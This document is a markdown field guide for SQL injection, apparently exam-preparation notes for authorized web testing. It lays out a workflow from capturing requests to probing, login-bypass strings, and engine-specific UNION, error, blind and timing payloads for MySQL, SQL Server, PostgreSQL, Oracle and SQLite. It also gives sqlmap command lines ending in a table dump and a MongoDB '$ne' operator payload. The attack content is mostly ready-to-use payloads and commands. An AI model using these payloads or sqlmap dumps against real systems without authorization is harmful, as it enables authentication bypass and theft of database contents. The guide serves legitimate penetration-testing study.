# 🧬 Draft 3 — SQLi Engine Field Guide

**Concept:** one short common workflow, then one engine card containing its syntax. Return to the response router whenever the channel changes. `WSTG-INPV-05` · Authorized targets only.

```text
  ① CAPTURE ──► ② PROBE ──► ③ ROUTE ──► ④ ENGINE CARD ──► ⑤ ANSWER
                                  │
                                  └──────► sqlmap / blind fallback
```

Focus on the question's input and exact answer; for a count, test every relevant candidate. This is a practical guide, not a claim that every possible exam scenario is known.

## ① Capture

From Phase 1, select GET/POST/JSON fields, login/search fields, cookies and headers. Send each relevant original request to Burp Repeater; note the baseline body, status, redirects and stable content. Copy the **clean Raw request**, with current session, into a separate file:

```bash
mkdir -p recon
mousepad recon/req-name.txt &
```

**Reading the examples:** `1` is an example original value. Payload suffixes assume a single-quoted SQL context. Append to the actual value; remove the initial `'` in numeric context, or adapt quotes and parentheses. `-- -` includes MySQL's required whitespace. Encode only the value for its transport and avoid double encoding. Replace every `<...>` placeholder.

## ② Probe in Repeater

```text
1'
1' AND '1'='1        string true
1' AND '1'='2        string false
1 AND 1=1            numeric true
1 AND 1=2            numeric false
```

Change one field at a time; repeat and reverse promising true/false controls, accounting for dynamic content. A quote error, redirect or one delay alone is not proof; identical responses are inconclusive.

**Login branch:** try the following in the username, then password if appropriate, with the other field arbitrary. Confirm access to a protected page, not just a changed redirect. `--` works across the five engines; MySQL also accepts `#`.

```text
' OR '1'='1'-- -
' OR 1=1-- -
admin'-- -
" OR "1"="1"-- -
```

## ③ Response router

| What the response did | Meaning | Route |
|---|---|---|
| Quote caused a DB error | Candidate | Fingerprint below; repeat controls |
| True/false differ reliably | Boolean candidate | sqlmap or blind predicate |
| UNION marker renders | Visible row channel | Engine card → UNION |
| A forced error contains the selected value | Error channel | Engine card → error |
| True condition delays and false does not | Possible timing oracle | Engine card → timing; repeat controls |
| Identical responses, generic error or `403` | Inconclusive / possible filtering | Troubleshooting, then another input |

**Fingerprint:** use error text, sqlmap, or an engine card's true predicate and false control (`>0` → `=0`). Corroborate: function syntax can overlap, and lack of permission can cause false negatives. A confirmed blind oracle can go directly to sqlmap without a manual fingerprint.

## ④ Common extraction patterns

**UNION alignment — only if a visible channel may exist:**

```text
' ORDER BY 1-- -
' UNION ALL SELECT NULL,NULL,NULL-- -
' UNION ALL SELECT NULL,NULL,NULL FROM dual-- -    Oracle
```

Increase `ORDER BY` until the response changes; the previous number is a candidate count. Match it with `NULL`s, then replace each `NULL` in turn with `'marker'`. A rendered marker confirms a visible, compatible position; a normal response alone does not. Try an invalid original value or a false original condition if the original rows hide the marker.

**Engine-card convention:** each `SELECT` assumes **three columns, second visible**. Adapt the count/position, prepend `' UNION ALL ` and append `-- -`. For a normal row use `SELECT NULL,<COLUMN>,NULL FROM <TABLE>` and qualify its schema. Cast incompatible values to text. Oracle needs `FROM dual` only when the outer `SELECT` has no other source.

**Blind convention:** insert the card's predicate into `' AND (<PREDICATE>)-- -`. A repeatable true/false difference is the oracle; prefer sqlmap. If necessary, vary the character position and numeric threshold to infer only the answer; these examples assume ASCII-compatible characters.

**Timing convention:** last resort, only after other channels fail. Compare several baseline timings with repeated `1=1` and `1=2` controls. If only timing works, substitute the engine's blind predicate for `1=1` and manually infer a small, required value; stop if unstable. Do not bulk-extract or run time-based sqlmap on the exam network.

### 🐬 MySQL / MariaDB

| Need | Syntax |
|---|---|
| Fingerprint true suffix | `' AND LENGTH(DATABASE())>0-- -` |
| Version | `SELECT NULL,@@version,NULL` |
| Current DB | `SELECT NULL,DATABASE(),NULL` |
| Tables | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema=DATABASE()` |
| Columns | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='<TABLE>'` |
| Blind predicate | `ASCII(SUBSTRING((SELECT DATABASE()),1,1))>77` |
| Error | `' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -` |
| Timing | `' AND IF(1=1,SLEEP(3),0)=0-- -` |
| One row | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> LIMIT 1 OFFSET <OFFSET>)` |

`-- -` or `#` comments; MySQL's XML function can be unavailable. Error extraction needs a single-row, single-column subquery.

### 🪟 SQL Server

| Need | Syntax |
|---|---|
| Fingerprint true suffix | `' AND LEN(DB_NAME())>0-- -` |
| Version | `SELECT NULL,@@version,NULL` |
| Current DB | `SELECT NULL,DB_NAME(),NULL` |
| Tables | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema='<SCHEMA>'` |
| Columns | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema='<SCHEMA>' AND table_name='<TABLE>'` |
| Blind predicate | `ASCII(SUBSTRING((SELECT DB_NAME()),1,1))>77` |
| Error | `' AND 1=CONVERT(int,(SELECT @@version))-- -` |
| Timing | `'; IF (1=1) WAITFOR DELAY '0:0:3'-- -` |
| One row | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> OFFSET <OFFSET> ROWS FETCH NEXT 1 ROWS ONLY)` |

Timing requires stacked-query support. Conversion must fail on the selected text for its value to appear in an exposed error.

### 🐘 PostgreSQL

| Need | Syntax |
|---|---|
| Fingerprint true suffix | `' AND LENGTH(current_database())>0-- -` |
| Version | `SELECT NULL,version(),NULL` |
| Current DB | `SELECT NULL,current_database(),NULL` |
| Tables | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema='<SCHEMA>'` |
| Columns | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema='<SCHEMA>' AND table_name='<TABLE>'` |
| Blind predicate | `ASCII(SUBSTRING((SELECT current_database()),1,1))>77` |
| Error | `' AND 1=CAST((SELECT version()) AS int)-- -` |
| Timing | `' AND (SELECT CASE WHEN (1=1) THEN (SELECT 1 FROM pg_sleep(3)) ELSE 1 END)=1-- -` |
| One row | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> LIMIT 1 OFFSET <OFFSET>)` |

Conversion must fail on the selected text for its value to appear in an exposed error.

### 🔶 Oracle

| Need | Syntax |
|---|---|
| Fingerprint true suffix | `' AND LENGTH(SYS_CONTEXT('USERENV','DB_NAME'))>0-- -` |
| Version | `SELECT NULL,banner,NULL FROM v$version` |
| Current DB | `SELECT NULL,SYS_CONTEXT('USERENV','DB_NAME'),NULL FROM dual` |
| Tables | `SELECT NULL,table_name,NULL FROM all_tables WHERE owner='<SCHEMA>'` |
| Columns | `SELECT NULL,column_name,NULL FROM all_tab_columns WHERE owner='<SCHEMA>' AND table_name='<TABLE>'` |
| Blind predicate | `ASCII(SUBSTR((SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual),1,1))>77` |
| Error | No portable value-bearing example here; use UNION, blind or sqlmap. |
| Timing | `' AND (CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('x',3) ELSE 1 END)=1-- -` |
| One row | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> OFFSET <OFFSET> ROWS FETCH NEXT 1 ROWS ONLY)` |

`v$version` and `DBMS_PIPE` require appropriate access; row limiting shown requires Oracle 12c+. Owner and table names are often uppercase.

### 🪶 SQLite

| Need | Syntax |
|---|---|
| Fingerprint true suffix | `' AND LENGTH(sqlite_version())>0-- -` |
| Version | `SELECT NULL,sqlite_version(),NULL` |
| Current DB | File-based; no equivalent server DB name. |
| Tables | `SELECT NULL,name,NULL FROM sqlite_master WHERE type='table'` |
| Columns | `SELECT NULL,name,NULL FROM pragma_table_info('<TABLE>')` |
| Blind predicate | `unicode(substr((SELECT sqlite_version()),1,1))>77` |
| Error | No portable value-bearing example here; use UNION, blind or sqlmap. |
| Timing | No built-in sleep; do not generate delay using expensive joins. |
| One row | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> LIMIT 1 OFFSET <OFFSET>)` |

Table-valued `pragma_table_info` requires SQLite 3.16+. No built-in sleep means a failed timing probe cannot rule out SQLi.

### Using the card results

- **One row:** put the scalar expression in the visible UNION column, e.g. `' UNION ALL SELECT NULL,<EXPRESSION>,NULL-- -`; add `FROM dual` before the comment for Oracle. `<KEY>` must order rows stably and `<OFFSET>` starts at zero.
- **Nth column:** order catalog results by `ordinal_position` (information_schema), `column_id` (Oracle) or `cid` (SQLite); verify the position rather than assuming display order.
- **Error:** replace the version subquery with a single-row, single-column query. A generic `500` is not a data channel. Slice truncation with `SUBSTRING` on MySQL/SQL Server/PostgreSQL or `SUBSTR` on Oracle/SQLite.

## ⑤ Automate and answer

One sqlmap instance at a time; use the clean request. Proxy is optional and requires Burp listening. Run only the commands needed.

```bash
SQLMAP=(sqlmap -r "recon/req-name.txt" -p "<PARAM>" --batch --technique=BEUQ --risk=1 --threads=2 --proxy="http://127.0.0.1:8080")
"${SQLMAP[@]}" --level=1
"${SQLMAP[@]}" --banner --current-db
"${SQLMAP[@]}" --dbs
"${SQLMAP[@]}" -D "<DB>" --tables
"${SQLMAP[@]}" -D "<DB>" -T "<TABLE>" --columns
"${SQLMAP[@]}" -D "<DB>" -T "<TABLE>" -C "<COLUMN>" --dump --where="<condition>"
```

Omit `--where` if no specific row condition is known. DBMS capabilities vary, especially for SQLite. If detection fails, verify the request, session, CSRF, parameter and proxy, then retry once with `--level=3 --risk=1`. `BEUQ` excludes time (`T`) **and stacked** (`S`, which can use delays), so it cannot extract a timing-only or stacked-only finding. No flag guarantees harmlessness; avoid write operations and stop if unstable.

**Close:** record endpoint, input, payload and control, engine if known, technique and exact answer. Copy clean requests and output to host storage before a reset. For counts, distinguish candidates from confirmed findings and check all relevant inputs.

### Conditional side routes

- **NoSQL symptom:** MongoDB error or operator-bearing input → try JSON field value `{"$ne":null}` in Repeater and verify access. JSON alone is not evidence; sqlmap is not a MongoDB tool.
- **Out-of-band:** only if permitted and other channels fail; check callback reachability first. See [study notes](<../📝 notes.md>).

## 🔧 Troubleshooting strip

| Symptom | Action |
|---|---|
| No signal | Check context, encoding, session and other inputs. Identical responses are inconclusive; timing is conditional. |
| Unstable pair | Repeat and reverse controls; account for CSRF, caching, dynamic content and redirects. |
| Login only redirects | Verify a protected page; a changed redirect or error alone is not bypass. |
| UNION count/marker fails | Recheck count, every text position, types and Oracle `FROM dual`; try a false original condition. |
| Missing data | Verify schema/owner, case, permissions, single-row subquery, engine version and pagination. |
| Error generic or truncated | Verify the value actually appears; extract smaller chunks or switch channels. |
| sqlmap misses/target lags | Check request, `-p`, auth/CSRF and proxy; try level 3 once; stop if unstable. A miss does not negate manual proof. |
| Timing inconsistent / `403` | Repeat controls and baseline; check engine/permissions, network variance, encoding and filtering. |
| Reset | Restore saved request and evidence from host; refresh tokens. |

[Lite guide](<../🪶 phase-walkthrough-lite.md>) · [Cheatsheet](<../📜 cheatsheet.md>) · [Labs](<../🧪 LABS/SQLi.md>)
